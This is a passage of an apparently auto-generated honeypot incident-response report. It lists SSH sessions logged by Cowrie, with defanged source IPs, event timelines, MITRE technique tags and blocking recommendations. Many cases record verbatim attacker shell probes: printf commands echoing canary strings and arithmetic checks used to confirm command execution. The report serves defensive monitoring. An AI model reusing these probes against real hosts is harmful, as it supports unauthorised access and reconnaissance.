| `2026-12-28 03:18:36` | `cowrie.session.connect` |
| `2026-12-28 03:18:36` | `cowrie.client.version` |
| `2026-12-28 03:18:36` | `cowrie.client.kex` |
| `2026-12-28 03:18:38` | `cowrie.login.success` |
| `2026-12-28 03:18:40` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `47.79.237[.]128` to AbuseIPDB if not already reported
- [ ] Block `47.79.237[.]128` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-b27fd189c052

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]71` |
| **First Seen** | 2026-12-28 03:19 |
| **Last Seen** | 2026-12-28 03:19 |
| **Session Duration** | 7s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_e1172947e57893a2b0395aea30fd3f25_small_control'"'"' '"'"'check_e1172947e57893a2b0395aea30fd3f25'"'"'', printf '\n%s|%s\n' 'check_e1172947e57893a2b0395aea30fd3f25_small_control' 'check_e1172947e57893a2b0395aea30fd3f25', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_e1172947e57893a2b0395aea30fd3f25_small_math'"'"' "$((795*658+6))"', (795*658+6, printf '\n%s|%s\n' 'check_e1172947e57893a2b0395aea30fd3f25_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-28 03:19:12` | `cowrie.session.connect` |
| `2026-12-28 03:19:12` | `cowrie.client.version` |
| `2026-12-28 03:19:13` | `cowrie.client.kex` |
| `2026-12-28 03:19:14` | `cowrie.login.success` |
| `2026-12-28 03:19:16` | `cowrie.client.size` |
| `2026-12-28 03:19:17` | `cowrie.session.params` |
| `2026-12-28 03:19:17` | `cowrie.command.input` |
| `2026-12-28 03:19:17` | `cowrie.command.input` |
| `2026-12-28 03:19:17` | `cowrie.command.input` |
| `2026-12-28 03:19:17` | `cowrie.command.input` |
| `2026-12-28 03:19:17` | `cowrie.command.input` |
| `2026-12-28 03:19:17` | `cowrie.command.input` |
| `2026-12-28 03:19:17` | `cowrie.command.input` |
| `2026-12-28 03:19:17` | `cowrie.command.input` |
| `2026-12-28 03:19:17` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]71` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]71` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-885d2aebb428

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]71` |
| **First Seen** | 2026-12-28 03:20 |
| **Last Seen** | 2026-12-28 03:20 |
| **Session Duration** | 8s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_4d7edcc0eba9847a54f44b0b481757ad_small_control'"'"' '"'"'check_4d7edcc0eba9847a54f44b0b481757ad'"'"'', printf '\n%s|%s\n' 'check_4d7edcc0eba9847a54f44b0b481757ad_small_control' 'check_4d7edcc0eba9847a54f44b0b481757ad', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_4d7edcc0eba9847a54f44b0b481757ad_small_math'"'"' "$((896*26+51))"', (896*26+51, printf '\n%s|%s\n' 'check_4d7edcc0eba9847a54f44b0b481757ad_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-28 03:20:37` | `cowrie.session.connect` |
| `2026-12-28 03:20:37` | `cowrie.client.version` |
| `2026-12-28 03:20:37` | `cowrie.client.kex` |
| `2026-12-28 03:20:40` | `cowrie.login.success` |
| `2026-12-28 03:20:42` | `cowrie.client.size` |
| `2026-12-28 03:20:43` | `cowrie.session.params` |
| `2026-12-28 03:20:43` | `cowrie.command.input` |
| `2026-12-28 03:20:43` | `cowrie.command.input` |
| `2026-12-28 03:20:43` | `cowrie.command.input` |
| `2026-12-28 03:20:43` | `cowrie.command.input` |
| `2026-12-28 03:20:43` | `cowrie.command.input` |
| `2026-12-28 03:20:43` | `cowrie.command.input` |
| `2026-12-28 03:20:43` | `cowrie.command.input` |
| `2026-12-28 03:20:43` | `cowrie.command.input` |
| `2026-12-28 03:20:43` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]71` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]71` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-880226db374c

| Field | Detail |
|---|---|
| **Source IP** | `115.79.42[.]240` |
| **First Seen** | 2026-12-28 03:21 |
| **Last Seen** | 2026-12-28 03:21 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-28 03:21:32` | `cowrie.session.connect` |
| `2026-12-28 03:21:32` | `cowrie.client.version` |
| `2026-12-28 03:21:32` | `cowrie.client.kex` |
| `2026-12-28 03:21:33` | `cowrie.login.success` |
| `2026-12-28 03:21:35` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `115.79.42[.]240` to AbuseIPDB if not already reported
- [ ] Block `115.79.42[.]240` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-7126df5f9738

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]71` |
| **First Seen** | 2026-12-28 03:22 |
| **Last Seen** | 2026-12-28 03:22 |
| **Session Duration** | 10s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_35e4c4ba279abf16b78c7dce58e17270_small_control'"'"' '"'"'check_35e4c4ba279abf16b78c7dce58e17270'"'"'', printf '\n%s|%s\n' 'check_35e4c4ba279abf16b78c7dce58e17270_small_control' 'check_35e4c4ba279abf16b78c7dce58e17270', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_35e4c4ba279abf16b78c7dce58e17270_small_math'"'"' "$((836*813+23))"', (836*813+23, printf '\n%s|%s\n' 'check_35e4c4ba279abf16b78c7dce58e17270_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-28 03:22:00` | `cowrie.session.connect` |
| `2026-12-28 03:22:01` | `cowrie.client.version` |
| `2026-12-28 03:22:01` | `cowrie.client.kex` |
| `2026-12-28 03:22:04` | `cowrie.login.success` |
| `2026-12-28 03:22:06` | `cowrie.client.size` |
| `2026-12-28 03:22:06` | `cowrie.session.params` |
| `2026-12-28 03:22:07` | `cowrie.command.input` |
| `2026-12-28 03:22:07` | `cowrie.command.input` |
| `2026-12-28 03:22:07` | `cowrie.command.input` |
| `2026-12-28 03:22:07` | `cowrie.command.input` |
| `2026-12-28 03:22:07` | `cowrie.command.input` |
| `2026-12-28 03:22:07` | `cowrie.command.input` |
| `2026-12-28 03:22:07` | `cowrie.command.input` |
| `2026-12-28 03:22:07` | `cowrie.command.input` |
| `2026-12-28 03:22:07` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]71` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]71` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-17622408192b

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]71` |
| **First Seen** | 2026-12-28 03:23 |
| **Last Seen** | 2026-12-28 03:23 |
| **Session Duration** | 8s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_6f4b53e6c63f6419962ba761008bb26a_small_control'"'"' '"'"'check_6f4b53e6c63f6419962ba761008bb26a'"'"'', printf '\n%s|%s\n' 'check_6f4b53e6c63f6419962ba761008bb26a_small_control' 'check_6f4b53e6c63f6419962ba761008bb26a', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_6f4b53e6c63f6419962ba761008bb26a_small_math'"'"' "$((576*668+71))"', (576*668+71, printf '\n%s|%s\n' 'check_6f4b53e6c63f6419962ba761008bb26a_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-28 03:23:22` | `cowrie.session.connect` |
| `2026-12-28 03:23:23` | `cowrie.client.version` |
| `2026-12-28 03:23:23` | `cowrie.client.kex` |
| `2026-12-28 03:23:25` | `cowrie.login.success` |
| `2026-12-28 03:23:27` | `cowrie.client.size` |
| `2026-12-28 03:23:28` | `cowrie.session.params` |
| `2026-12-28 03:23:28` | `cowrie.command.input` |
| `2026-12-28 03:23:28` | `cowrie.command.input` |
| `2026-12-28 03:23:28` | `cowrie.command.input` |
| `2026-12-28 03:23:28` | `cowrie.command.input` |
| `2026-12-28 03:23:28` | `cowrie.command.input` |
| `2026-12-28 03:23:28` | `cowrie.command.input` |
| `2026-12-28 03:23:28` | `cowrie.command.input` |
| `2026-12-28 03:23:28` | `cowrie.command.input` |
| `2026-12-28 03:23:28` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]71` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]71` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-754e08ea9102

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]71` |
| **First Seen** | 2026-12-28 03:24 |
| **Last Seen** | 2026-12-28 03:24 |
| **Session Duration** | 8s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_5d75355be6071a8f5c54d7a3e2ee427d_small_control'"'"' '"'"'check_5d75355be6071a8f5c54d7a3e2ee427d'"'"'', printf '\n%s|%s\n' 'check_5d75355be6071a8f5c54d7a3e2ee427d_small_control' 'check_5d75355be6071a8f5c54d7a3e2ee427d', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_5d75355be6071a8f5c54d7a3e2ee427d_small_math'"'"' "$((995*777+64))"', (995*777+64, printf '\n%s|%s\n' 'check_5d75355be6071a8f5c54d7a3e2ee427d_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-28 03:24:50` | `cowrie.session.connect` |
| `2026-12-28 03:24:50` | `cowrie.client.version` |
| `2026-12-28 03:24:50` | `cowrie.client.kex` |
| `2026-12-28 03:24:53` | `cowrie.login.success` |
| `2026-12-28 03:24:55` | `cowrie.client.size` |
| `2026-12-28 03:24:55` | `cowrie.session.params` |
| `2026-12-28 03:24:56` | `cowrie.command.input` |
| `2026-12-28 03:24:56` | `cowrie.command.input` |
| `2026-12-28 03:24:56` | `cowrie.command.input` |
| `2026-12-28 03:24:56` | `cowrie.command.input` |
| `2026-12-28 03:24:56` | `cowrie.command.input` |
| `2026-12-28 03:24:56` | `cowrie.command.input` |
| `2026-12-28 03:24:56` | `cowrie.command.input` |
| `2026-12-28 03:24:56` | `cowrie.command.input` |
| `2026-12-28 03:24:56` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]71` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]71` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-9919ba742ba2

| Field | Detail |
|---|---|
| **Source IP** | `121.41.23[.]27` |
| **First Seen** | 2026-12-28 03:26 |
| **Last Seen** | 2026-12-28 03:26 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-28 03:26:12` | `cowrie.session.connect` |
| `2026-12-28 03:26:12` | `cowrie.client.version` |
| `2026-12-28 03:26:12` | `cowrie.client.kex` |
| `2026-12-28 03:26:13` | `cowrie.login.success` |
| `2026-12-28 03:26:15` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `121.41.23[.]27` to AbuseIPDB if not already reported
- [ ] Block `121.41.23[.]27` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-8ded9730dd61

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]71` |
| **First Seen** | 2026-12-28 03:26 |
| **Last Seen** | 2026-12-28 03:26 |
| **Session Duration** | 9s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_263652f7743be12790d6b5dc2925a185_small_control'"'"' '"'"'check_263652f7743be12790d6b5dc2925a185'"'"'', printf '\n%s|%s\n' 'check_263652f7743be12790d6b5dc2925a185_small_control' 'check_263652f7743be12790d6b5dc2925a185', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_263652f7743be12790d6b5dc2925a185_small_math'"'"' "$((810*429+83))"', (810*429+83, printf '\n%s|%s\n' 'check_263652f7743be12790d6b5dc2925a185_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-28 03:26:20` | `cowrie.session.connect` |
| `2026-12-28 03:26:21` | `cowrie.client.version` |
| `2026-12-28 03:26:21` | `cowrie.client.kex` |
| `2026-12-28 03:26:24` | `cowrie.login.success` |
| `2026-12-28 03:26:26` | `cowrie.client.size` |
| `2026-12-28 03:26:26` | `cowrie.session.params` |
| `2026-12-28 03:26:27` | `cowrie.command.input` |
| `2026-12-28 03:26:27` | `cowrie.command.input` |
| `2026-12-28 03:26:27` | `cowrie.command.input` |
| `2026-12-28 03:26:27` | `cowrie.command.input` |
| `2026-12-28 03:26:27` | `cowrie.command.input` |
| `2026-12-28 03:26:27` | `cowrie.command.input` |
| `2026-12-28 03:26:27` | `cowrie.command.input` |
| `2026-12-28 03:26:27` | `cowrie.command.input` |
| `2026-12-28 03:26:27` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]71` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]71` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-ed31b92c3b77

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]71` |
| **First Seen** | 2026-12-28 03:27 |
| **Last Seen** | 2026-12-28 03:28 |
| **Session Duration** | 9s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_461f338807a3b919faec0fdc5b621369_small_control'"'"' '"'"'check_461f338807a3b919faec0fdc5b621369'"'"'', printf '\n%s|%s\n' 'check_461f338807a3b919faec0fdc5b621369_small_control' 'check_461f338807a3b919faec0fdc5b621369', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_461f338807a3b919faec0fdc5b621369_small_math'"'"' "$((6*310+7))"', (6*310+7, printf '\n%s|%s\n' 'check_461f338807a3b919faec0fdc5b621369_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-28 03:27:56` | `cowrie.session.connect` |
| `2026-12-28 03:27:56` | `cowrie.client.version` |
| `2026-12-28 03:27:56` | `cowrie.client.kex` |
| `2026-12-28 03:27:58` | `cowrie.login.success` |
| `2026-12-28 03:28:00` | `cowrie.client.size` |
| `2026-12-28 03:28:01` | `cowrie.session.params` |
| `2026-12-28 03:28:03` | `cowrie.command.input` |
| `2026-12-28 03:28:03` | `cowrie.command.input` |
| `2026-12-28 03:28:03` | `cowrie.command.input` |
| `2026-12-28 03:28:03` | `cowrie.command.input` |
| `2026-12-28 03:28:03` | `cowrie.command.input` |
| `2026-12-28 03:28:03` | `cowrie.command.input` |
| `2026-12-28 03:28:03` | `cowrie.command.input` |
| `2026-12-28 03:28:03` | `cowrie.command.input` |
| `2026-12-28 03:28:03` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]71` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]71` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-89522e09e147

| Field | Detail |
|---|---|
| **Source IP** | `35.206.136[.]135` |
| **First Seen** | 2026-12-28 03:29 |
| **Last Seen** | 2026-12-28 03:29 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-28 03:29:17` | `cowrie.session.connect` |
| `2026-12-28 03:29:17` | `cowrie.client.version` |
| `2026-12-28 03:29:17` | `cowrie.client.kex` |
| `2026-12-28 03:29:19` | `cowrie.login.success` |
| `2026-12-28 03:29:19` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.206.136[.]135` to AbuseIPDB if not already reported
- [ ] Block `35.206.136[.]135` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-6f9788d32fd4

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]71` |
| **First Seen** | 2026-12-28 03:29 |
| **Last Seen** | 2026-12-28 03:29 |
| **Session Duration** | 9s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_ba98d1e73868e404e42c479c75fb5135_small_control'"'"' '"'"'check_ba98d1e73868e404e42c479c75fb5135'"'"'', printf '\n%s|%s\n' 'check_ba98d1e73868e404e42c479c75fb5135_small_control' 'check_ba98d1e73868e404e42c479c75fb5135', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_ba98d1e73868e404e42c479c75fb5135_small_math'"'"' "$((910*222+45))"', (910*222+45, printf '\n%s|%s\n' 'check_ba98d1e73868e404e42c479c75fb5135_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-28 03:29:27` | `cowrie.session.connect` |
| `2026-12-28 03:29:28` | `cowrie.client.version` |
| `2026-12-28 03:29:28` | `cowrie.client.kex` |
| `2026-12-28 03:29:31` | `cowrie.login.success` |
| `2026-12-28 03:29:33` | `cowrie.client.size` |
| `2026-12-28 03:29:33` | `cowrie.session.params` |
| `2026-12-28 03:29:34` | `cowrie.command.input` |
| `2026-12-28 03:29:34` | `cowrie.command.input` |
| `2026-12-28 03:29:34` | `cowrie.command.input` |
| `2026-12-28 03:29:34` | `cowrie.command.input` |
| `2026-12-28 03:29:34` | `cowrie.command.input` |
| `2026-12-28 03:29:34` | `cowrie.command.input` |
| `2026-12-28 03:29:34` | `cowrie.command.input` |
| `2026-12-28 03:29:34` | `cowrie.command.input` |
| `2026-12-28 03:29:34` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]71` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]71` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-42f1fadc28b5

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]71` |
| **First Seen** | 2026-12-28 03:30 |
| **Last Seen** | 2026-12-28 03:31 |
| **Session Duration** | 9s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_c4c6217d02f3b8a7482ba6569d475b06_small_control'"'"' '"'"'check_c4c6217d02f3b8a7482ba6569d475b06'"'"'', printf '\n%s|%s\n' 'check_c4c6217d02f3b8a7482ba6569d475b06_small_control' 'check_c4c6217d02f3b8a7482ba6569d475b06', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_c4c6217d02f3b8a7482ba6569d475b06_small_math'"'"' "$((525*646+32))"', (525*646+32, printf '\n%s|%s\n' 'check_c4c6217d02f3b8a7482ba6569d475b06_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-28 03:30:59` | `cowrie.session.connect` |
| `2026-12-28 03:31:00` | `cowrie.client.version` |
| `2026-12-28 03:31:00` | `cowrie.client.kex` |
| `2026-12-28 03:31:02` | `cowrie.login.success` |
| `2026-12-28 03:31:04` | `cowrie.client.size` |
| `2026-12-28 03:31:05` | `cowrie.session.params` |
| `2026-12-28 03:31:06` | `cowrie.command.input` |
| `2026-12-28 03:31:06` | `cowrie.command.input` |
| `2026-12-28 03:31:06` | `cowrie.command.input` |
| `2026-12-28 03:31:06` | `cowrie.command.input` |
| `2026-12-28 03:31:06` | `cowrie.command.input` |
| `2026-12-28 03:31:06` | `cowrie.command.input` |
| `2026-12-28 03:31:06` | `cowrie.command.input` |
| `2026-12-28 03:31:06` | `cowrie.command.input` |
| `2026-12-28 03:31:06` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]71` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]71` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### Additional priority cases (317) — compact view

| Case | Severity | Source IP | First Seen | Auth | Cmds | DL | TTPs |
|---|---|---|---|---|---|---|---|
| IR-e860712c739f | HIGH | `129.121.143[.]33` | 2026-12-28 03:31 | Y | 0 | 0 | `T1078 · T1592` |
| IR-acdcb354924a | HIGH | `92.118.39[.]71` | 2026-12-28 03:32 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-6e900092a29b | HIGH | `101.47.158[.]56` | 2026-12-28 03:33 | Y | 0 | 0 | `T1078 · T1592` |
| IR-5c26977dd747 | HIGH | `92.118.39[.]71` | 2026-12-28 03:34 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-7a71db95c362 | HIGH | `8.222.217[.]70` | 2026-12-28 03:34 | Y | 0 | 0 | `T1078 · T1592` |
| IR-58232eab9da1 | HIGH | `92.118.39[.]71` | 2026-12-28 03:35 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-67b57160803a | HIGH | `92.118.39[.]71` | 2026-12-28 03:36 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d005e48c1451 | HIGH | `92.118.39[.]71` | 2026-12-28 03:38 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-30b8737a1b05 | HIGH | `8.222.182[.]245` | 2026-12-28 03:39 | Y | 0 | 0 | `T1078 · T1592` |
| IR-ac1b7b47aa0d | HIGH | `92.118.39[.]71` | 2026-12-28 03:39 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-e0277e56a1a8 | HIGH | `188.165.230[.]109` | 2026-12-28 03:40 | Y | 0 | 0 | `T1078` |
| IR-d5a859f56045 | HIGH | `8.222.137[.]128` | 2026-12-28 03:41 | Y | 0 | 0 | `T1078 · T1592` |
| IR-43b6e994f964 | HIGH | `92.118.39[.]71` | 2026-12-28 03:41 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-28d6c63c479b | HIGH | `188.165.209[.]190` | 2026-12-28 03:41 | Y | 0 | 0 | `T1078` |
| IR-7f9f143bfdc0 | HIGH | `92.118.39[.]71` | 2026-12-28 03:42 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-2b5c434098a8 | HIGH | `92.118.39[.]71` | 2026-12-28 03:44 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-df37abb8a6d6 | HIGH | `47.245.81[.]171` | 2026-12-28 03:44 | Y | 0 | 0 | `T1078 · T1592` |
| IR-525e0021cdeb | HIGH | `92.118.39[.]71` | 2026-12-28 03:45 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-4e26b9992396 | HIGH | `8.216.128[.]108` | 2026-12-28 03:46 | Y | 0 | 0 | `T1078 · T1592` |
| IR-1aaf30428946 | HIGH | `92.118.39[.]71` | 2026-12-28 03:47 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-e9964a4517f1 | HIGH | `92.118.39[.]71` | 2026-12-28 03:48 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-68f9b7ab9cef | HIGH | `92.118.39[.]71` | 2026-12-28 03:49 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-a379dc8fdc79 | HIGH | `92.118.39[.]71` | 2026-12-28 03:51 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-efa9bd43dda0 | HIGH | `159.89.37[.]57` | 2026-12-28 03:52 | Y | 0 | 0 | `T1078 · T1592` |
| IR-c92cf84580f5 | HIGH | `5.222.97[.]206` | 2026-12-28 03:52 | Y | 0 | 0 | `T1078 · T1592` |
| IR-6554d814bfb3 | HIGH | `92.118.39[.]71` | 2026-12-28 03:52 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-c2386a8f8bad | HIGH | `92.118.39[.]71` | 2026-12-28 03:53 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-6b2b9972bd0b | HIGH | `92.118.39[.]71` | 2026-12-28 03:55 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-13824a014464 | HIGH | `92.118.39[.]71` | 2026-12-28 03:56 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-582544f13415 | HIGH | `92.118.39[.]71` | 2026-12-28 03:58 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-9820e2adee57 | HIGH | `92.118.39[.]71` | 2026-12-28 03:59 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-2a1c1ef2487d | HIGH | `92.118.39[.]10` | 2026-12-28 04:00 | Y | 4 | 0 | `T1078 · T1083` |
| IR-f01c7fa10776 | HIGH | `92.118.39[.]71` | 2026-12-28 04:01 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-a02cebac9538 | HIGH | `193.47.62[.]147` | 2026-12-28 04:01 | Y | 1 | 0 | `T1078 · T1592` |
| IR-6c6fd67ff095 | HIGH | `92.118.39[.]71` | 2026-12-28 04:02 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-7fcb86b7f9d2 | HIGH | `92.118.39[.]71` | 2026-12-28 04:03 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-7fae0223658b | HIGH | `157.245.247[.]254` | 2026-12-28 04:04 | Y | 0 | 0 | `T1078 · T1592` |
| IR-8ab27f4aa43e | HIGH | `92.118.39[.]71` | 2026-12-28 04:05 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-b920f9a6cc95 | HIGH | `92.118.39[.]71` | 2026-12-28 04:06 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-230fb61f032e | HIGH | `92.118.39[.]71` | 2026-12-28 04:07 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-7cd5a1ff5575 | HIGH | `92.118.39[.]71` | 2026-12-28 04:09 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-c3899e5a22fb | HIGH | `92.118.39[.]71` | 2026-12-28 04:10 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-962fea9e7425 | HIGH | `47.116.193[.]109` | 2026-12-28 04:11 | Y | 0 | 0 | `T1078 · T1592` |
| IR-a7b4dc17067d | HIGH | `92.118.39[.]71` | 2026-12-28 04:12 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-5ae8a812a902 | HIGH | `92.118.39[.]71` | 2026-12-28 04:13 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-b29ddfe43461 | HIGH | `92.118.39[.]71` | 2026-12-28 04:14 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-cd9c72b56293 | HIGH | `129.121.36[.]186` | 2026-12-28 04:15 | Y | 0 | 0 | `T1078 · T1592` |
| IR-826e68113c23 | HIGH | `47.236.126[.]103` | 2026-12-28 04:15 | Y | 0 | 0 | `T1078 · T1592` |
| IR-b11266885d40 | HIGH | `92.118.39[.]71` | 2026-12-28 04:16 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
